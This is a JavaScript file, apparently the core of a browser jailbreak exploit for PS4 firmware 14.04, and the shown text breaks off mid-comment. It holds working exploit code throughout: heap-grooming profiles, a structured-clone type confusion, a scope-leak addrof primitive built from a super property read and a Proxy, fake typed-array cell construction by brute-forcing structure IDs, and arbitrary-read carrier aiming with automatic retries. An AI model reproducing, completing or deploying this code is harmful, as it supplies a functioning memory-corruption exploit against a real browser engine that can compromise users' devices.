let DRAIN_COUNT = 512;
const AUTO_RETRY_DELAY_MS = 1500;

let K = 2;
const DUPLICATE_INDEX = 2;
// run54: the control slot and the filler length are now configuration, not
// constants. The alias target came back as filler[32764] on every confused
// attempt, and 32764 is exactly (0x10000 - 8) / 2 -- the root array's length
// leaking into the back-reference index. Whether that index is fixed or scales
// with the graph decides everything: if it is fixed, a small enough graph puts
// it past the end of the value table and the read becomes the predecessor
// butterfly, which is the primitive the whole plan needs.
let CONTROL_INDEX = 0xffff;
const CONTROL_INT = -64000;
function fillerBigints() { return K - 1; }
let FILLER_LEN = 0xfffd;
const EXPECTED_LENGTH = 0x50001;
const CELL_BYTES = 0x30;
const FUNCTION_BYTES = 0x20;
const NATIVE_EXECUTABLE_BYTES = 0x38;
const HOLDER_BYTES = 0x40;

const HX1400_LIGHT_CORE =
  new URLSearchParams(location.search).get("hx1400") === "1";

// Heap profile, chosen with ?mem. The no-parameter default used to be "no
// profile" (drain 512 x 64 KB = ~32 MB per attempt), which is enough to run a
// PS4 browser out of system memory after a few attempts. 14.04 matches the
// tuned run47 profile, so default to that instead; ?mem=1..5 still overrides.
const HX_MEM_LEVEL = (function () {
  try {
    const q = new URLSearchParams(location.search).get("mem");
    const n = parseInt(q || (HX1400_LIGHT_CORE ? "2" : "5"), 10);
    if (Number.isFinite(n) && n >= 1 && n <= 5) return n;
  } catch (e) {}

  return HX1400_LIGHT_CORE ? 2 : 5;
})();

const HX_MEM_PROFILES = [
  null,

  {
    name: "mem1-balanced",
    slots: 3000000,
    drain: 48,
    drainsz: 0x8000,
    slab: 0x300000,
    bfly: 0x60000,
    sep: 0x8000,
    early: 0x60000,
    guard: 0x70000,
    pred: 0x60000,
    final: 0x60000,
  },

  {
    name: "mem2-low",
    slots: 1500000,
    drain: 24,
    drainsz: 0x8000,
    slab: 0x200000,
    bfly: 0x40000,
    sep: 0x8000,
    early: 0x40000,
    guard: 0x50000,
    pred: 0x40000,
    final: 0x40000,
  },

  {
    name: "mem3-verylow",
    slots: 400000,
    drain: 12,
    drainsz: 0x4000,
    slab: 0x100000,
    bfly: 0x30000,
    sep: 0x4000,
    early: 0x30000,
    guard: 0x40000,
    pred: 0x30000,
    final: 0x30000,
  },

  {
    name: "mem4-minimum",
    slots: 500000,
    drain: 8,
    drainsz: 0x4000,
    slab: 0x100000,
    bfly: 0x20000,
    sep: 0x4000,
    early: 0x20000,
    guard: 0x30000,
    pred: 0x20000,
    final: 0x20000,
  },

  {
    // run47: tuned from reference launch.js (v=hen184-run47).
    // bfly/early/final/sep were too small — clone butterfly never landed.
    name: "mem5-run47",
    slots: 8700000,
    drain: 16,
    drainsz: 0x4000,
    slab: 0x290000,
    bfly: 0x60000,
    sep: 0x10000,
    early: 0x60000,
    guard: 0x50000,
    pred: 0x50000,
    final: 0x80010,
  },
];

const HX_MEM =
  HX_MEM_PROFILES[HX_MEM_LEVEL] || null;


// How large the carrier may grow at most. `chars` comes out of the confused
// string, so it is a heap lottery -- measured between 924,176 and 34,478,608,
// a factor of 37. Only the large regime needs the 96 MB; in the small one
// 1.85 MB is enough. So the carrier starts small and grows only when
// `sourceCovered` rejects an attempt, which keeps the largest piece of work
// out of the window in which fakeHost's layout has to hold still.
const CARRIER_CAP = HX_MEM ? HX_MEM.slots : 12000000;

let CARRIER_SLOTS = Math.min(CARRIER_CAP, 400000);
let CARRIER_BYTES = CARRIER_SLOTS * 8;

// A rejection does not draw a new lottery ticket: within one page load
// `chars` is stable, so a run that is refused once will be refused again with
// exactly the same minSlots. Too low a ceiling therefore fails the whole page
// rather than a single attempt, and the ceiling has to carry the largest
// regime (measured 8,619,650). Starting small and growing exactly keeps the
// ordinary case light all the same.
const CARRIER_MAX = 9000000; // 72 MB

function growCarrier(minSlots) {
  const cap = Math.min(CARRIER_CAP, CARRIER_MAX);
  if (CARRIER_SLOTS >= cap) return false;
  // Grow EXACTLY, with no margin: every byte beyond the measured need is
  // heap pressure for nothing, and heap pressure is what makes the GC move
  // things at the wrong moment.
  //
  // Doubling was tried instead, on the reasoning that it reaches the larger
  // draw one attempt sooner. That reasoning rested on reading `chars` as a
  // size, which it is not -- see the head-word oracle below. With the oracle
  // in place this branch is only reached on a build the oracle does not
  // recognise, and that is the last place to be spending twice the heap.
  if (minSlots > cap) return false;
  CARRIER_SLOTS = Math.min(cap, Math.max(minSlots, CARRIER_SLOTS * 4));
  CARRIER_BYTES = CARRIER_SLOTS * 8;
  return true;
}

// fakeHost becomes a dictionary (three `delete`s), and a dictionary lets the
// GC rearrange things. Between building it and the critical load sit 65,532
// objects, a serialization of this graph, the carrier butterfly with its
// write loop and two timer steps. If q2/q3 get pushed out of the inline
// slots along the way, the faked cell's vector and length are 0, every index
// lies out of bounds, `candidate[i]` is `undefined` -- and that reads back as
// 0x30 zero bytes: `zero-header-miss`. So fakeHost is built late, right
// before it is needed, and the carrier is allocated ahead of it.

const symbolToString = Symbol.prototype.toString;

const _gOverride = (function () {
  const out = {};
  try {
    const params = new URLSearchParams(location.search);
    // run58: typing on a controller is the real bottleneck, so known parameter
    // sets get one-letter names. ?x=1 is the groom measured on a working 14.04
    // build (groom n=512, predecessor 65536 qwords = 0x80000).
    const preset = params.get("x");
    if (preset === "1" || preset === "dev") {
      out.drain = 512;
      out.pred = 0x80000;
    }
    const q = params.getAll("g");
    for (const item of q) {
      const [k, v] = item.split(":");
      const n = v && v.startsWith("0x") ? parseInt(v, 16) : parseInt(v, 10);
      if (k && n > 0) out[k] = n;
    }
  } catch (e) {}
  return out;
})();
const _g = (name, dflt) =>
  typeof _gOverride[name] === "number" ? _gOverride[name] : dflt;
if (typeof _gOverride.drain === "number") {
  DRAIN_COUNT = _gOverride.drain;
} else if (HX_MEM) {
  DRAIN_COUNT = HX_MEM.drain;
}

const DRAIN_SIZE = _g("drainsz", HX_MEM ? HX_MEM.drainsz : 0x10000);
const SLAB_SIZE = _g("slab", HX_MEM ? HX_MEM.slab : 0x400000);
const BUTTERFLY_HOLE_SIZE = _g("bfly", HX_MEM ? HX_MEM.bfly : 0x81000);
const SEPARATOR_SIZE = _g("sep", HX_MEM ? HX_MEM.sep : 0x10000);
const EARLY_HOLE_SIZE = _g("early", HX_MEM ? HX_MEM.early : 0x70000);
const GUARD_SIZE = _g("guard", HX_MEM ? HX_MEM.guard : 0x90000);
const PREDECESSOR_SIZE = _g("pred", HX_MEM ? HX_MEM.pred : 0x80000);
const FINAL_HOLE_SIZE = _g("final", HX_MEM ? HX_MEM.final : 0x80000);

// 150 ms of idling before the critical load is an invitation to the GC.
const CAPTURE_DELAY_MS = _g("cap", 50);
const COMPOSE_DELAY_MS = _g("comp", 100);

// Without the carrier -- that one grows, and is added in the getter below.
const CORE_MEM_WITHOUT_CARRIER =
  DRAIN_COUNT * DRAIN_SIZE +
  BUTTERFLY_HOLE_SIZE * 2 +
  SEPARATOR_SIZE * 2 +
  EARLY_HOLE_SIZE +
  GUARD_SIZE +
  PREDECESSOR_SIZE +
  FINAL_HOLE_SIZE;

globalThis.__CORE_MEM_INFO =
  Object.freeze({
    hx1400: HX1400_LIGHT_CORE,
    memLevel: HX_MEM_LEVEL,
    profile: HX_MEM ? HX_MEM.name : null,

    // A getter, because the carrier grows: a plain field would keep showing
    // the starting value after the first growth and the readout would lie.
    get slots() {
      return CARRIER_SLOTS;
    },
    get carrierBytes() {
      return CARRIER_BYTES;
    },
    slotsStart: CARRIER_SLOTS,
    slotsCap: CARRIER_CAP,

    drainCount: DRAIN_COUNT,
    drainSize: DRAIN_SIZE,

    get estimatedBytes() {
      return CORE_MEM_WITHOUT_CARRIER + CARRIER_BYTES;
    },
  });


const RW_BUFFER_SIZE = 0x100;

const IDENT_OFFSET = 0x20;

const LEAK_SLOT_INDEX = 2;
const LEAK_SLOT_OFFSET = 0x10 + 8 * LEAK_SLOT_INDEX;

const REVISION = "slopkit-core-20";
const attemptKey = `${REVISION}:attempts`;

const burstKey = `${REVISION}:burst`;

const rwHeader = new Uint8Array(CELL_BYTES);
const targetHeader = new Uint8Array(NATIVE_EXECUTABLE_BYTES);
const holderHeader = new Uint8Array(HOLDER_BYTES);
const scratchBits = new ArrayBuffer(8);
const scratchBytes = new Uint8Array(scratchBits);
const scratchWords = new Uint32Array(scratchBits);
const scratchDouble = new Float64Array(scratchBits);

const identityMagic = new Uint8Array([
  0x5a, 0xa5, 0xc3, 0x3c, 0xde, 0xad, 0xbe, 0xef,
]);
const identityBytes = new Uint8Array(8);

let attemptNumber = 0;
let attemptCeiling = 0;
let keepIndex = 0;
let stopped = false;
let keepAlive = null;
let onEvent = null;
let criticalBarrier = null;
let settleResolve = null;
let settleReject = null;
let running = false;

let referenceTarget = null;
let rwBuffer = null;
let rwView = null;
let rwMirror = null;
let targetBuffer = null;
let targetView = null;
const nativeTarget = parseInt;
let fakeHost = null;
let lengthWord = null;
let anchorElement = null;
let markerObjectA = null;
let markerObjectB = null;
let targetHolder = null;
let holderGuardA = null;
let holderGuardB = null;
let fillerGraph = null;
let outerGraph = null;

let leakedScope = null;
let getterCarrier = null;
let preparedSymbolObject = null;
let capturedString = null;
let capturedWords = null;
let copiedLength = 0;
let captureState = 0;
let captureError = null;
let hostAddress = NaN;
let fakeAddress = NaN;

let predecessorWords = null;
let predecessorStr = null;
let pointerLow = 0;
let pointerHigh = 0;
let targetAddress = NaN;
let targetAddressLow = 0;
let targetAddressHigh = 0;
let nativeTargetAddress = NaN;
let anchorElementAddress = NaN;
let markerAAddress = NaN;
let markerBAddress = NaN;

let rwOriginalVector = NaN;
let rwHeaderOK = false;
let holderHeaderOK = false;
let functionHeaderOK = false;
let nativeExecutableHeaderOK = false;
let functionStructureID = 0;
let nativeExecutableStructureID = 0;
let executableAddress = NaN;
let nativeFunctionAddress = NaN;
let nativeConstructorAddress = NaN;
let pointersRepeated = false;
let restoreObserved = false;
let retrySafe = false;
let retryScheduled = false;
let attemptPersisted = false;
let candidateEverReturned = false;
let candidateMutationStarted = false;
let zeroHeaderMiss = false;
let identityResult = 0;

// run52: every attempt is a lottery draw. The give-up line should say how the
// draws actually fell -- clean clones, placement throws, or a slot that really
// did come back confused -- instead of leaving "attempt ceiling" as the whole
// story. charsMin/Max record the addrof string regime seen across the page.
const tally = { clean: 0, threw: 0, confused: 0, charsMin: 0, charsMax: 0 };

let compositionState = 0;
let compositionLength = 0;
let compositionError = null;

let liveCandidate = null;
let fakeReleased = false;

const UNSEEN = -1;
const profile = {
  carrierSID: UNSEEN,
  carrierType: UNSEEN,
  carrierFlags: UNSEEN,
  carrierMode: UNSEEN,
  carrierByte28: UNSEEN,
  holderSID: UNSEEN,
  holderType: UNSEEN,
  holderFlags: UNSEEN,
  functionSID: UNSEEN,
  functionType: UNSEEN,
  functionFlags: UNSEEN,
  nativeExecSID: UNSEEN,
  nativeExecType: UNSEEN,
  nativeExecFlags: UNSEEN,
  cellSize: UNSEEN,

  vectorOffset: 0x10,
  inlineSlotOffset: 0x10,
  butterflyOffset: 0x08,
  vectorOffsetMeasured: false,
};

function resetProfile() {
  profile.carrierSID = UNSEEN;
  profile.carrierType = UNSEEN;
  profile.carrierFlags = UNSEEN;
  profile.carrierMode = UNSEEN;
  profile.carrierByte28 = UNSEEN;
  profile.holderSID = UNSEEN;
  profile.holderType = UNSEEN;
  profile.holderFlags = UNSEEN;
  profile.functionSID = UNSEEN;
  profile.functionType = UNSEEN;
  profile.functionFlags = UNSEEN;
  profile.nativeExecSID = UNSEEN;
  profile.nativeExecType = UNSEEN;
  profile.nativeExecFlags = UNSEEN;
}

function hex(value) {
  return `0x${value.toString(16)}`;
}

function buffer(size) {
  // run45: JSArray butterfly holes in JSValue Gigacage.
  // String holes (fastMalloc, run42-44) proved wrong pool — arrlen always 65536.
  // Clone outer-array butterfly lives in JSValue Gigacage; Array holes match.
  const slots = Math.max(1, (size >> 3) - 1);
  const a = new Array(slots);
  for (let i = 0; i < slots; i++) a[i] = 1.5;
  return a;
}

function allZero(bytes, start, end) {
  for (let i = start; i < end; ++i) {
    if (bytes[i] !== 0) return false;
  }
  return true;
}

function uint32At(bytes, offset) {
  return (
    bytes[offset] +
    bytes[offset + 1] * 0x100 +
    bytes[offset + 2] * 0x10000 +
    bytes[offset + 3] * 0x1000000
  );
}

function low48At(bytes, offset) {
  return (
    bytes[offset] +
    bytes[offset + 1] * 0x100 +
    bytes[offset + 2] * 0x10000 +
    bytes[offset + 3] * 0x1000000 +
    bytes[offset + 4] * 0x100000000 +
    bytes[offset + 5] * 0x10000000000
  );
}

function readBytes(destination, source, count) {
  for (let i = 0; i < count; ++i) destination[i] = source[i];
}

function sameBytes(left, right, count) {
  for (let i = 0; i < count; ++i) {
    if (left[i] !== right[i]) return false;
  }
  return true;
}

function readTwiceMatches(destination, source, count) {
  readBytes(destination, source, count);
  return sameBytes(destination, source, count);
}

function aimCarrier(candidate, address) {
  const high = Math.floor(address / 0x100000000);
  scratchWords[0] = address - high * 0x100000000;
  scratchWords[1] = high;
  for (let i = 0; i < 8; ++i) candidate[0x10 + i] = scratchBytes[i];
}

function restoreCarrier(candidate) {
  for (let i = 0; i < 8; ++i) candidate[0x10 + i] = rwHeader[0x10 + i];
}

function pointerFromWords(words, offset) {
  if (words[offset + 3] !== 0) return NaN;
  return (
    words[offset] +
    words[offset + 1] * 0x10000 +
    words[offset + 2] * 0x100000000
  );
}

function plausibleCell(value) {
  return (
    value > 0x100000000 &&
    value <= 0xffffffffffff &&
    value <= 9007199254740991 &&
    Math.floor(value) === value &&
    value % 8 === 0
  );
}

function plausibleAddress(value) {
  return (
    value >= 0 &&
    value <= 0xffffffffffff &&
    value <= 9007199254740991 &&
    Math.floor(value) === value
  );
}

function canonicalLow48(bytes, offset) {
  return bytes[offset + 6] === 0 && bytes[offset + 7] === 0;
}

function dumpHex(bytes, count) {
  let out = "";
  for (let i = 0; i < count; ++i) out += bytes[i].toString(16).padStart(2, "0");
  return out;
}

function encodedHeaderNumber() {
  const raw = new ArrayBuffer(8);
  const u32 = new Uint32Array(raw);
  const f64 = new Float64Array(raw);
  u32[0] = 0x00004250;
  u32[1] = 0x01062800;
  return f64[0];
}

// run51: the reference's Uint8Array structureID (0x4250) resolves to a plain
// object on 14.04, so the faked cell has no indexed storage, candidate[i] is
// undefined and every byte reads back 0. Structure IDs are dense and assigned
// by a counter, so the real one can be found at run time: rewrite the fake
// cell's header and ask the cell for its prototype. Only a structure whose
// prototype is Uint8Array.prototype passes.
function headerNumber(sid, indexingType, type, flags, cellState) {
  scratchBytes[0] = sid & 0xff;
  scratchBytes[1] = (sid >>> 8) & 0xff;
  scratchBytes[2] = (sid >>> 16) & 0xff;
  scratchBytes[3] = (sid >>> 24) & 0xff;
  scratchBytes[4] = indexingType & 0xff;
  scratchBytes[5] = type & 0xff;
  scratchBytes[6] = flags & 0xff;
  scratchBytes[7] = cellState & 0xff;
  // The top word is non-zero, so JSC stores this double bit-for-bit instead
  // of adding its 1<<49 double tag.
  return scratchDouble[0];
}

let uint8StructureID = 0;

function findUint8Structure(candidate) {
  let low = 0x20;
  let high = 0x5000;
  try {
    const q = new URLSearchParams(location.search);
    const lo = parseInt(q.get("sidlo"), 10);
    const hi = parseInt(q.get("sidhi"), 10);
    if (lo > 0) low = lo;
    if (hi > 0) high = hi;
  } catch (_) {}

  let firstTag = "?";
  let samples = "";
  let sampleCount = 0;
  let nonObjectProtos = 0;
  const objectProto = Object.prototype;
  for (let sid = low; sid <= high; ++sid) {
    fakeHost.q0 = headerNumber(sid, 0, 0x28, 0x06, 0x01);
    if (sid === low) {
      try {
        firstTag = ({}).toString.call(candidate);
      } catch (_) {}
    }
    // run51: a scan that never changes the prototype proves nothing on its
    // own -- a candidate that is not the faked cell cannot be steered at all.
    // Sampling the class and own-property count over the range separates
    // "structure IDs live in a different range" from "the rewrite is dead".
    // The sample lines are split into short emits: the on-console rows are
    // photographed, and long rows lose their tail to OCR.
    if (sampleCount < 8 && (sid === low || (sid & 0x3ff) === 0)) {
      let tag = "?";
      let names = -1;
      try {
        tag = String(({}).toString.call(candidate)).slice(8, -1);
      } catch (error) {
        tag = "!" + (error && error.name ? error.name : "?");
      }
      try {
        names = Object.getOwnPropertyNames(candidate).length;
      } catch (error) {
        names = "!";
      }
      samples += `0x${sid.toString(16)}:${tag}:${names};`;
      sampleCount++;
    }
    let proto;
    try {
      proto = Object.getPrototypeOf(candidate);
    } catch (_) {
      continue;
    }
    if (proto !== objectProto) nonObjectProtos++;
    if (proto === Uint8Array.prototype) {
      emit(
        "U8-STRUCTURE-FOUND",
        `sid=0x${sid.toString(16)}-scanned=${sid - low}` +
          `-nonobj=${nonObjectProtos}`,
      );
      return sid;
    }
  }
  emit(
    "U8-STRUCTURE-MISS",
    `range=0x${low.toString(16)}..0x${high.toString(16)}` +
      `-first=${String(firstTag).slice(0, 20)}` +
      `-nonobj=${nonObjectProtos}`,
  );
  if (samples !== "") {
    const pieces = samples.split(";");
    for (let c = 0; c < pieces.length; c += 4) {
      const chunk = pieces.slice(c, c + 4).filter((s) => s !== "").join(";");
      if (chunk !== "") emit("U8-SCAN-SAMPLES", chunk + ";");
    }
  }
  return 0;
}

function emit(tag, detail) {
  if (onEvent === null) return;
  try {
    onEvent(tag, detail === undefined ? "" : String(detail), attemptNumber);
  } catch {}
}

// run51: when the header reads back as zeros there are two unrelated causes --
// the clone slot really points at our faked cell, or it points at some ordinary
// object from the deserializer. Naming the object is what tells them apart, so
// compare the candidate against every tracked object first (pure pointer
// compares, nothing is dereferenced).
function candidateIdentityLine(candidate) {
  const probes = [
    ["ref", referenceTarget],
    ["lenword", lengthWord],
    ["tview", targetView],
    ["tbuf", targetBuffer],
    ["mirror", rwMirror],
    ["anchor", anchorElement],
    ["markA", markerObjectA],
    ["markB", markerObjectB],
    ["guardA", holderGuardA],
    ["guardB", holderGuardB],
    ["native", nativeTarget],
  ];
  let hits = "";
  for (let i = 0; i < probes.length; ++i) {
    if (candidate === probes[i][1]) hits += probes[i][0] + ",";
  }
  return hits === "" ? "none" : hits.slice(0, -1);
}

// If the candidate really is the cell at fakeAddress, then reading its own
// properties reads the inline slots that follow q0: the first property of the
// fake structure lands on q2 (== rwView) and the second on q3 (== lengthWord).
// A hit is therefore proof that the confused slot points at our object.
function candidateSlotLine(candidate) {
  try {
    const names = Object.getOwnPropertyNames(candidate);
    let hits = "";
    const upto = Math.min(names.length, 6);
    for (let i = 0; i < upto; ++i) {
      let value;
      try {
        value = candidate[names[i]];
      } catch (_) {
        continue;
      }
      if (value === rwView) hits += "V";
      else if (value === lengthWord) hits += "L";
      else if (value === targetHolder) hits += "T";
      else if (value === fakeHost) hits += "H";
    }
    return `${names.length}:${hits === "" ? "-" : hits}`;
  } catch (error) {
    return "!" + (error && error.name ? error.name : "?");
  }
}

function candidateShapeLine(candidate) {
  try {
    const names = Object.getOwnPropertyNames(candidate);
    return names.length === 0 ? "none" : names.slice(0, 5).join("|");
  } catch (error) {
    return "!" + (error && error.name ? error.name : "?");
  }
}

// run52: "is this an ordinary object from the deserializer, or our cell?"
// answers itself in two words -- a plain object has Object.prototype and an
// empty key set, while a faked typed-array cell has neither.
function candidateKindLine(candidate) {
  let proto = "?";
  try {
    const p = Object.getPrototypeOf(candidate);
    if (p === Object.prototype) proto = "Object.prototype";
    else if (p === null) proto = "null";
    else if (p === Uint8Array.prototype) proto = "Uint8Array.prototype";
    else if (p === Array.prototype) proto = "Array.prototype";
    else proto = "other";
  } catch (error) {
    proto = "!" + (error && error.name ? error.name : "?");
  }
  let keys = -1;
  try {
    keys = Object.keys(candidate).length;
  } catch (error) {
    keys = "!";
  }
  return `proto=${proto}-keys=${keys}`;
}

function checkCarrierIdentity(candidate) {
  if (
    !plausibleAddress(rwOriginalVector) ||
    rwOriginalVector % 8 !== 0 ||
    IDENT_OFFSET + 8 > RW_BUFFER_SIZE
  )
    return 0;
  aimCarrier(candidate, rwOriginalVector + IDENT_OFFSET);
  readBytes(identityBytes, rwView, 8);
  restoreCarrier(candidate);
  return sameBytes(identityBytes, identityMagic, 8) && rwView[0] === 0x3c
    ? 1
    : -1;
}

function runIdentityProof(candidate) {
  candidateMutationStarted = true;
  identityResult = checkCarrierIdentity(candidate);
  return identityResult === 1;
}

function ceilingReached() {
  return attemptCeiling > 0 && attemptNumber >= attemptCeiling;
}

function giveUp(reason) {
  stopped = true;
  emit(
    "SSV-TALLY",
    `clean=${tally.clean}-threw=${tally.threw}` +
      `-confused=${tally.confused}` +
      `-chars=${tally.charsMin}..${tally.charsMax}`,
  );
  emit("CORE-GIVE-UP", `reason=${reason}-attempts=${attemptNumber}`);
  const reject = settleReject;
  settleResolve = null;
  settleReject = null;
  running = false;
  if (reject !== null)
    reject(
      new Error(`core: gave up after ${attemptNumber} attempts (${reason})`),
    );
}

function failed() {
  if (ceilingReached()) {
    giveUp("attempt-ceiling");
    return;
  }
  emit("AUTO-RETRY-AFTER-FAILURE", `attempt=${attemptNumber}`);
  stopped = false;
  retryScheduled = false;
  setTimeout(() => {
    try {
      history.replaceState(null, "");
    } catch {}
    attemptNumber++;
    startAttempt();
  }, AUTO_RETRY_DELAY_MS);
}

function releaseAttemptAllocations() {
  referenceTarget = null;
  rwBuffer = null;
  rwView = null;
  rwMirror = null;
  targetBuffer = null;
  targetView = null;
  fakeHost = null;
  lengthWord = null;
  anchorElement = null;
  markerObjectA = null;
  markerObjectB = null;
  targetHolder = null;
  holderGuardA = null;
  holderGuardB = null;
  fillerGraph = null;
  outerGraph = null;
  leakedScope = null;
  getterCarrier = null;
  preparedSymbolObject = null;
  capturedString = null;
  capturedWords = null;
  predecessorWords = null;
  predecessorStr = null;
  keepAlive = null;
  try {
    history.replaceState(null, "");
  } catch {}
  if (typeof globalThis.gc === "function") {
    try {
      globalThis.gc();
    } catch {}
  }
}

function scheduleSafeRetry(reason) {
  if (retryScheduled || stopped) return;
  const candidateStateSafe =
    !candidateEverReturned || (zeroHeaderMiss && !candidateMutationStarted);

  if (
    !retrySafe ||
    !candidateStateSafe ||
    candidateMutationStarted ||
    !attemptPersisted
  ) {
    emit(
      "AUTO-RETRY-NOT-SCHEDULED",
      `reason=${reason}` +
        `-safe=${retrySafe}` +
        `-candidate-seen=${candidateEverReturned}` +
        `-candidate-mutated=${candidateMutationStarted}` +
        `-candidate-state-safe=${candidateStateSafe}` +
        `-attempt-persisted=${attemptPersisted}`,
    );
    failed();
    return;
  }
  if (ceilingReached()) {
    giveUp("attempt-ceiling");
    return;
  }

  retryScheduled = true;
  const nextAttempt = attemptNumber + 1;
  emit("AUTO-RETRY-SCHEDULED", `reason=${reason}-next-attempt=${nextAttempt}`);
  releaseAttemptAllocations();
  setTimeout(
    () => {
      const candidateStillSafe =
        !candidateEverReturned || (zeroHeaderMiss && !candidateMutationStarted);
      if (
        !retrySafe ||
        !candidateStillSafe ||
        candidateMutationStarted ||
        stopped
      ) {
        emit(
          "AUTO-RETRY-CANCELLED",
          `reason=${reason}` +
            `-retry-safe=${retrySafe}` +
            `-candidate-safe=${candidateStillSafe}` +
            `-candidate-mutated=${candidateMutationStarted}`,
        );
        failed();
        return;
      }

      attemptNumber = nextAttempt;
      startAttempt();
    },
    Math.max(AUTO_RETRY_DELAY_MS, 750),
  );
}

function finishEarlySafeAttempt(tag, extra, reason) {
  retrySafe = true;
  emit(
    tag,
    `${extra}-retry-safe=true-candidate-seen=false` +
      "-candidate-mutated=false",
  );
  scheduleSafeRetry(reason);
}

function resetAttemptState() {
  referenceTarget = null;
  rwBuffer = null;
  rwView = null;
  rwMirror = null;
  targetBuffer = null;
  targetView = null;
  fakeHost = null;
  lengthWord = null;
  anchorElement = null;
  markerObjectA = null;
  markerObjectB = null;
  targetHolder = null;
  holderGuardA = null;
  holderGuardB = null;
  fillerGraph = null;
  outerGraph = null;
  leakedScope = null;
  getterCarrier = null;
  preparedSymbolObject = null;
  capturedString = null;
  capturedWords = null;
  copiedLength = 0;
  captureState = 0;
  captureError = null;
  hostAddress = NaN;
  fakeAddress = NaN;
  predecessorWords = null;
  predecessorStr = null;
  keepAlive = new Array(DRAIN_COUNT + 6);
  keepIndex = 0;
  pointerLow = 0;
  pointerHigh = 0;
  targetAddress = NaN;
  targetAddressLow = 0;
  targetAddressHigh = 0;
  nativeTargetAddress = NaN;
  anchorElementAddress = NaN;
  markerAAddress = NaN;
  markerBAddress = NaN;
  rwOriginalVector = NaN;
  rwHeaderOK = false;
  holderHeaderOK = false;
  functionHeaderOK = false;
  nativeExecutableHeaderOK = false;
  functionStructureID = 0;
  nativeExecutableStructureID = 0;
  executableAddress = NaN;
  nativeFunctionAddress = NaN;
  nativeConstructorAddress = NaN;
  pointersRepeated = false;
  restoreObserved = false;
  retrySafe = false;
  retryScheduled = false;
  candidateEverReturned = false;
  candidateMutationStarted = false;
  zeroHeaderMiss = false;
  identityResult = 0;
  identityBytes.fill(0);
  compositionState = 0;
  compositionLength = 0;
  compositionError = null;
  liveCandidate = null;
  resetProfile();
  rwHeader.fill(0);
  targetHeader.fill(0);
  holderHeader.fill(0);
}

// run54: one page load can sample several graph shapes instead of one shape
// per reload, because every attempt already rebuilds the store. `?sweep=1`
// walks a preset ladder that brackets the alias index; `?fl=`/`?ci=` pin a
// single shape for a focused run.
//
// The ladder is built around the one number the last run measured: the
// confused slot aliased filler[32764]. Shapes where 32764 is inside the value
// table should alias a filler element; shapes where the table is smaller than
// 32764 should read past its end.
// run56: step 0 proved the alias target is ours, and steps 1-2 proved the
// reference table holds objects only -- a number at the last slot moved the
// alias one place back (fl-1 -> fl-2). That is the lever:
//
//   the index is the filler length, the table only contains objects, so a tail
//   of numbers makes the table shorter than the index and the lookup runs past
//   its end -- into whatever the groom put there, which is the predecessor
//   butterfly filled with the fake cell address.
//
// `tail` is the OOB distance: table = fl - tail, index = fl - 1.
const SWEEP_LADDER = [
  { fl: 0x7ff0, ci: 0x50000, k: 1 },
  { fl: 0x7ff0, ci: 0x50000, k: 2 },
  { fl: 0x7ff0, ci: 0x50000, k: 3 },
  { fl: 0x7ff0, ci: 0x50000, k: 4 },
  { fl: 0x7ff0, ci: 0x50000, k: 5 },
  { fl: 0x7ff0, ci: 0x50000, k: 6 },
];

let sweepLadder = null;
let sweepIndex = 0;
let lastSlotMode = "obj";   // "obj" | "tag" | "dbl" | "dblenc" | "tail"
let lastTagValue = 0;
let tailCount = 8;          // numbers at the end of the filler: object-table shrink
// run57: the alias always resolves to the last object, so the only remaining
// question about this bug is whether the slot holds a clone of that object or
// the original itself. A live original would make the alias far more valuable
// than a copy, because the object can still be manipulated from the outside.
let lastProbe = null;

function initSweep() {
  let q = null;
  try { q = new URLSearchParams(location.search); } catch (e) { return; }
  const fl = parseInt(q.get("fl"), 0);
  const ci = parseInt(q.get("ci"), 0);
  if (fl > 0) FILLER_LEN = fl;
  if (ci > 0) CONTROL_INDEX = ci;
  const last = q.get("last");
  if (last === "tag" || last === "dbl" || last === "dblenc" || last === "tail") {
    lastSlotMode = last;
  }
  const tail = parseInt(q.get("tail"), 0);
  if (tail > 0) { tailCount = tail; lastSlotMode = "tail"; }
  if (last === "tag") lastTagValue = parseInt(q.get("tag"), 0) || 0x71;
  if (q.get("sweep") === "1") sweepLadder = SWEEP_LADDER;
}

function applySweepConfig() {
  if (sweepLadder === null) { return; }
  const cfg = sweepLadder[sweepIndex % sweepLadder.length];
  FILLER_LEN = cfg.fl;
  CONTROL_INDEX = cfg.ci;
  if (cfg.k) K = cfg.k;
  lastSlotMode = cfg.last || "obj";
  if (cfg.tail) tailCount = cfg.tail;
  emit(
    "SSV-CONFIG",
    `step=${sweepIndex % sweepLadder.length}-fl=0x${cfg.fl.toString(16)}` +
      `-ci=0x${cfg.ci.toString(16)}-last=${lastSlotMode}-tail=${tailCount}`,
  );
  sweepIndex++;
}

function startAttempt() {
  if (fakeReleased) return;
  if (stopped) return;
  resetAttemptState();
  applySweepConfig();
  try {
    sessionStorage.setItem(attemptKey, String(attemptNumber));
    attemptPersisted =
      sessionStorage.getItem(attemptKey) === String(attemptNumber);
  } catch {}
  emit(
    "ATTEMPT-START",
    `attempt-persisted=${attemptPersisted}` +
      `-capture-ms=${CAPTURE_DELAY_MS}-compose-ms=${COMPOSE_DELAY_MS}`,
  );
  try {
    buildAndStoreGraph();
    prepareAddrof();
  } catch (error) {
    finishEarlySafeAttempt(
      "SETUP-THREW",
      `${error?.name}:${String(error?.message).slice(0, 80)}`,
      "setup-threw",
    );
  }
}

function leakScopeObject() {
  class Leaker {
    leak() {
      return super.foo;
    }
  }
  Leaker.prototype.__proto__ = new Proxy(
    {},
    {
      get: function (target, property, receiver) {
        return receiver;
      },
    },
  );
  const leak = Leaker.prototype.leak;
  return (function () {
    return leak();
  })();
}

function prepareSymbolWrapper(F) {
  leakedScope = leakScopeObject();
  if (leakedScope === undefined || leakedScope === null)
    throw new Error("scope-not-leaked");

  for (let i = 0; i < 512; i++) leakedScope[`p${i}`] = i;
  for (let j = 0; j < 8; j++) leakedScope[j] = 1.1 * j;

  Object.defineProperty(leakedScope, "g", { get: F, configurable: true });
  return Object(leakedScope.g);
}

function buildFakeHost() {
  rwBuffer = new ArrayBuffer(RW_BUFFER_SIZE);
  rwView = new Uint8Array(rwBuffer);
  rwMirror = new Uint8Array(rwBuffer);
  rwMirror[0] = 0x3c;

  targetBuffer = new ArrayBuffer(0x20);
  targetView = new Uint8Array(targetBuffer);
  targetView[0] = 0xa5;
  lengthWord = { keep: 0x51515151 };

  // run50: the fake cell is the 0x20-byte record that the clone's confused
  // slot points at (fakeAddress = host + 0x10, i.e. the object's first inline
  // property slot). It has to be byte-exact AND stay put.
  //
  // The previous shape built SIX properties and `delete`d q1/q4/q5. Deleting
  // a non-last property reifies the object to dictionary mode, and
